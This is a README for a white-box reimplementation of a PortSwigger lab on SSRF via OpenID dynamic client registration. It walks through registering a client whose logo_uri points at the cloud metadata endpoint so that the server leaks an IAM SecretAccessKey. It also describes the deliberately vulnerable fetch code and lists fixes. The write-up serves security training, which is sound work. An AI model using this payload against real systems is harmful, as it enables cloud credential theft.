# Lab: SSRF via OpenID dynamic client registration

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python/aiohttp + Docker)
>
> **Objective:** register your own client application via the OAuth service's dynamic registration endpoint and abuse the `logo_uri` property to make the server fetch `http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/`, stealing the cloud environment's secret access key.

A white-box recreation: one aiohttp process plays both the **blog** (`blog.lvh.me:4100`) and the **OAuth service** (`oauth.lvh.me:4100`), routed by Host header — like the real lab where they are separate sites.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Site | URL | Role |
|---|---|---|
| OAuth service | http://oauth.lvh.me:4100 | OIDC provider with `/reg` dynamic registration |
| Blog | http://blog.lvh.me:4100 | client app + "Submit solution" endpoint |

```bash
python tests/verify_ssrf.py      # full chain (plain Python, no deps)
```

---

## 2. The challenge

OIDC **dynamic client registration** (`POST /reg`) lets *anyone* register a client application without authentication. Among the accepted metadata is `logo_uri` — the URL of the app's logo, which the OAuth service fetches **server-side** to display on the consent page (`GET /client/<id>/logo`).

That fetch is the SSRF sink: any URL is honoured, including the cloud instance-metadata endpoint at `http://169.254.169.254/...` (faked in the container).

---

## 3. Step-by-step solution (mirrors the official one)

1. `GET /.well-known/openid-configuration` → `registration_endpoint` is `/reg`.
2. `POST /reg` with `{"redirect_uris": ["https://example.com"]}` → `201`, a fresh `client_id`.
3. `GET /client/<id>/logo` → the server fetches the client's `logo_uri` server-side.
4. Re-register with `"logo_uri": "<OOB probe URL>"` → confirm the server makes outbound requests to URLs you control.
5. Re-register with `"logo_uri": "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/"`, then `GET /client/<new-id>/logo` → the response **is the cloud metadata**, including `SecretAccessKey`.
6. Submit the key at `/submit-solution` → solved.

Raw transcript ([evidence/raw-ssrf-transcript.txt](evidence/raw-ssrf-transcript.txt)).

---

## 4. White-box: the vulnerable code

**The unauthenticated registration** (`server.py` → `reg`): accepts arbitrary JSON client metadata, including `logo_uri`, and stores it verbatim.

**The SSRF sink** (`server.py` → `client_logo`): fetches `logo_uri` server-side (in a worker thread) and streams the response back — no allowlist, no scheme/host restriction. Only the lab's `169.254.169.254` host is remapped to the in-process fake metadata endpoint so the attack works locally.

**The fake cloud metadata** (`server.py` → `metadata`): serves the `iam/security-credentials/admin/` document with the `SecretAccessKey` that the lab's submit endpoint checks.

Data flow:

```
POST /reg {"logo_uri": "http://169.254.169.254/..."}
   → client_id stored
GET /client/<id>/logo
   → server urlopen(logo_uri)   ← SSRF (server-side fetch of attacker URL)
   → response body returned to the attacker
   → SecretAccessKey leaked
```

The exploit requires three conditions: open dynamic registration + a client-controlled URL that the server fetches + no egress filtering on that fetch.

---

## 5. The fixes

| Layer | Flaw | Fix |
|---|---|---|
| Registration | `/reg` is unauthenticated | require registration tokens / initial access tokens |
| Fetch | server fetches arbitrary `logo_uri` | allowlist schemes+hosts, or fetch only from an allow-listed CDN |
| Egress | metadata IP reachable from the app | block link-local 169.254.0.0/16 at the network layer; IMDSv2 |
| Client metadata | URLs stored verbatim | validate all *_uri properties (https-only, registered hosts) |

---

## 6. Learning checklist

- [ ] Find the registration endpoint via the OIDC discovery document.
- [ ] Register a client with no credentials and confirm the logo is fetched from `logo_uri`.
- [ ] Turn `logo_uri` into SSRF against the cloud metadata endpoint.
- [ ] Explain why an unauthenticated `/reg` plus a server-side fetch is a full SSRF chain.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [SSRF via OpenID dynamic client registration](https://portswigger.net/web-security/oauth/lab-oauth-ssrf-via-openid-dynamic-client-registration).*